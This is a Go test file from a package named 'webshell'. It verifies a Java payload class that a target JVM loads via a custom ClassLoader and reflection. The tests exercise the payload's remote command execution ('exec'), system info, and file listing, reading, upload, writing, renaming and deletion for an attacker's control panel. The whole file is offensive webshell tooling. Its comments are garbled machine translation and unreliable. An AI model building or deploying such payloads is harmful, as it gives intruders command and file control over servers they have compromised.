package webshell

// javabuild_test.go — verify「runwhencompile」trueofcanproduceoutputcanexecutionofpayload。
//
// onlyassert「compilesuccess」isnot够of：class cangeneratebutloadfailed（classnamenot符、dependencylacklose、
// bytecodeversionpassedhigh）intargetendtableappearallissameonetype「connectnotabove」。thisheretoartifactputentertruecorrectof JVM
// hererunonesecondarycommandexecution，confirm defineClass + reflectioncallthisitemchainroutepass。

import (
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// javaHost targetendofmostsmallsameconstruct：custom ClassLoader frombytedefineclass，reflectiontune run()。
const javaHost = `import java.lang.reflect.*;
import java.nio.file.*;

public class Host {
    static final class L extends ClassLoader {
        private final byte[] b;
        L(byte[] b) { this.b = b; }
        Class<?> def() { return defineClass("forang.Payload", b, 0, b.length); }
    }
    public static void main(String[] a) throws Exception {
        byte[] b = Files.readAllBytes(Paths.get("forang", "Payload.class"));
        Class<?> c = new L(b).def();
        Method m = c.getMethod("run", String.class, String[].class);
        String[] args = new String[a.length - 1];
        for (int i = 1; i < a.length; i++) { args[i - 1] = a[i]; }
        System.out.print(m.invoke(null, a[0], (Object) args));
    }
}`

func TestBuildJavaPayload(t *testing.T) {
	ResetJavaPayloadCache()
	class, err := BuildJavaPayload()
	if err != nil {
		if strings.Contains(err.Error(), "not found javac") {
			t.Skip("thismachineno JDK，skippassedrunwhencompileverify")
		}
		t.Fatalf("compilefailed: %v", err)
	}
	if len(class) < 8 {
		t.Fatalf("artifactpassed短: %d byte", len(class))
	}
	if class[0] != 0xCA || class[1] != 0xFE || class[2] != 0xBA || class[3] != 0xBE {
		t.Fatal("notismergeway class（magic not符）")
	}
	major := binary.BigEndian.Uint16(class[6:8])
	if major > 52 {
		t.Fatalf("bytecodemainversion %d，highat Java 8 of 52，lowversiontargetendsession拒载", major)
	}
	t.Logf("class %d byte，mainversion %d", len(class), major)

	// secondsecondarymustgobufferexistandcontentonecause
	again, err := BuildJavaPayload()
	if err != nil || string(again) != string(class) {
		t.Fatalf("bufferexistreturnnotonecause: %v", err)
	}
}

func TestJavaPayloadRunsInJVM(t *testing.T) {
	ResetJavaPayloadCache()
	class, err := BuildJavaPayload()
	if err != nil {
		t.Skip("thismachineno JDK:", err)
	}
	javac, err := findJavac()
	if err != nil {
		t.Skip(err)
	}
	javaBin := filepath.Join(filepath.Dir(javac), "java")
	if _, statErr := os.Stat(javaBin + ".exe"); statErr == nil {
		javaBin += ".exe"
	} else if _, statErr := os.Stat(javaBin); statErr != nil {
		t.Skip("findnotto java canexecutionfile")
	}

	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, "forang"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "forang", "Payload.class"), class, 0o644); err != nil {
		t.Fatal(err)
	}
	hostPath := filepath.Join(dir, "Host.java")
	if err := os.WriteFile(hostPath, []byte(javaHost), 0o644); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command(javac, "-d", dir, hostPath).CombinedOutput(); err != nil {
		t.Fatalf("compilelodgemainfailed: %v\n%s", err, out)
	}

	run := func(op, arg string) string {
		cmd := exec.Command(javaBin, "-cp", dir, "Host", op, arg)
		// lodgemainbyeach otherforpathread forang/Payload.class，workdirectorymustisartifactplaceindirectory
		cmd.Dir = dir
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("%s executionfailed: %v\n%s", op, err, out)
		}
		return string(out)
	}

	if got := run("exec", "echo forang-ok"); !strings.Contains(got, "forang-ok") {
		t.Fatalf("commandexecutionoutputexception: %q", got)
	}
	if got := run("info", ""); !strings.Contains(got, "java.version=") {
		t.Fatalf("info outputexception: %q", got)
	}
	if got := run("ping", ""); !strings.Contains(got, PongMarker) {
		t.Fatalf("ping outputexception: %q", got)
	}
	// unknownoperationmustgo ERROR agreement，cannotsilentreturnemptystring
	if got := run("nosuchop", ""); !strings.HasPrefix(got, "ERROR:") {
		t.Fatalf("unknownoperationshouldreturn ERROR:，practical %q", got)
	}
}

// javaRunner compilelodgemainandreturnonecountcanpassmultiplejoinofexecutiondevice，byandartifactplaceindirectory。
// fileoperationneedpass 2-3 countparameter，singlejoinlodgemaincoveragenotto。
func javaRunner(t *testing.T) func(op string, args ...string) string {
	t.Helper()
	ResetJavaPayloadCache()
	class, err := BuildJavaPayload()
	if err != nil {
		t.Skip("thismachineno JDK:", err)
	}
	javac, err := findJavac()
	if err != nil {
		t.Skip(err)
	}
	javaBin := filepath.Join(filepath.Dir(javac), "java")
	if _, statErr := os.Stat(javaBin + ".exe"); statErr == nil {
		javaBin += ".exe"
	} else if _, statErr := os.Stat(javaBin); statErr != nil {
		t.Skip("findnotto java canexecutionfile")
	}
	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, "forang"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "forang", "Payload.class"), class, 0o644); err != nil {
		t.Fatal(err)
	}
	hostPath := filepath.Join(dir, "Host.java")
	if err := os.WriteFile(hostPath, []byte(javaHost), 0o644); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command(javac, "-d", dir, hostPath).CombinedOutput(); err != nil {
		t.Fatalf("compilelodgemainfailed: %v\n%s", err, out)
	}
	return func(op string, args ...string) string {
		argv := append([]string{"-cp", dir, "Host", op}, args...)
		cmd := exec.Command(javaBin, argv...)
		cmd.Dir = dir
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("%s executionfailed: %v\n%s", op, err, out)
		}
		return string(out)
	}
}

// TestJavaPayloadFileOps filemanagemustandscriptthiscarriersameformat：
// list output JSON countgroup（name/size/is_dir/mtime）、read output base64、thatremainingoutput OK。
// frontendbythissetagreementparse，formatone旦漂move，faceboardthenis「directoryparsefailed」。
func TestJavaPayloadFileOps(t *testing.T) {
	run := javaRunner(t)

	work := t.TempDir()
	txt := filepath.Join(work, "hello.txt")
	if err := os.WriteFile(txt, []byte("hello-intext"), 0o644); err != nil {
		t.Fatal(err)
	}
	sub := filepath.Join(work, "subdir")
	if err := os.MkdirAll(sub, 0o755); err != nil {
		t.Fatal(err)
	}

	// list：fieldcompletefull、directorymark is_dir、intextnamenot损坏
	raw := run("list", work)
	var rows []struct {
		Name  string `json:"name"`
		Size  int64  `json:"size"`
		IsDir bool   `json:"is_dir"`
		Mtime int64  `json:"mtime"`
	}
	if err := json.Unmarshal([]byte(raw), &rows); err != nil {
		t.Fatalf("list outputnotismergeway JSON: %v\n%s", err, raw)
	}
	var gotFile, gotDir bool
	for _, r := range rows {
		if r.Name == "hello.txt" && !r.IsDir && r.Size == int64(len("hello-intext")) {
			gotFile = true
		}
		if r.Name == "subdir" && r.IsDir {
			gotDir = true
		}
	}
	if !gotFile || !gotDir {
		t.Fatalf("list lackfileordirectoryentry: %s", raw)
	}

	// read：base64，andcanrestoreintext
	b64 := strings.TrimSpace(run("read", txt))
	data, err := base64.StdEncoding.DecodeString(b64)
	if err != nil || string(data) != "hello-intext" {
		t.Fatalf("read resultnotfor: %v %q", err, string(data))
	}

	// write textthis → againreadback
	out := filepath.Join(work, "write.txt")
	if got := strings.TrimSpace(run("write", out, "contentABC")); got != "OK" {
		t.Fatalf("write textthisreturn %q", got)
	}
	if b, err := os.ReadFile(out); err != nil || string(b) != "contentABC" {
		t.Fatalf("writediskcontentnotfor: %v %q", err, string(b))
	}

	// write b64 → twoentermakebytecompletefullonecause（uploadbigfilegothisitemroute）
	bin := []byte{0x00, 0x01, 0xff, 0xfe, 0x7f, 0x80}
	binPath := filepath.Join(work, "bin.dat")
	if got := strings.TrimSpace(run("write", binPath, base64.StdEncoding.EncodeToString(bin), "b64")); got != "OK" {
		t.Fatalf("write b64 return %q", got)
	}
	if b, err := os.ReadFile(binPath); err != nil || string(b) != string(bin) {
		t.Fatalf("twoentermakewritedisknotonecause: %v %x", err, b)
	}

	// mkdir / rename / delete
	newDir := filepath.Join(work, "made")
	if got := strings.TrimSpace(run("mkdir", newDir)); got != "OK" {
		t.Fatalf("mkdir return %q", got)
	}
	if st, err := os.Stat(newDir); err != nil || !st.IsDir() {
		t.Fatalf("mkdir nottake effect: %v", err)
	}
	renamed := filepath.Join(work, "changename.txt")
	if got := strings.TrimSpace(run("rename", out, renamed)); got != "OK" {
		t.Fatalf("rename return %q", got)
	}
	if _, err := os.Stat(renamed); err != nil {
		t.Fatalf("rename nottake effect: %v", err)
	}
	if got := strings.TrimSpace(run("delete", renamed)); got != "OK" {
		t.Fatalf("delete return %q", got)
	}
	if _, err := os.Stat(renamed); !os.IsNotExist(err) {
		t.Fatalf("delete nottake effect: %v", err)
	}

	// errorpathsystemone ERROR frontsuffix，do notreturnemptystringletfrontendbyissuccess
	for _, c := range []struct{ op, arg string }{
		{"read", filepath.Join(work, "no-such-file")},
		{"list", filepath.Join(work, "no-such-dir")},
		{"delete", filepath.Join(work, "no-such-file")},
	} {
		if got := run(c.op, c.arg); !strings.HasPrefix(got, "ERROR:") {
			t.Fatalf("%s not existinwhenshouldreturn ERROR:，practical %q", c.op, got)
		}
	}
}
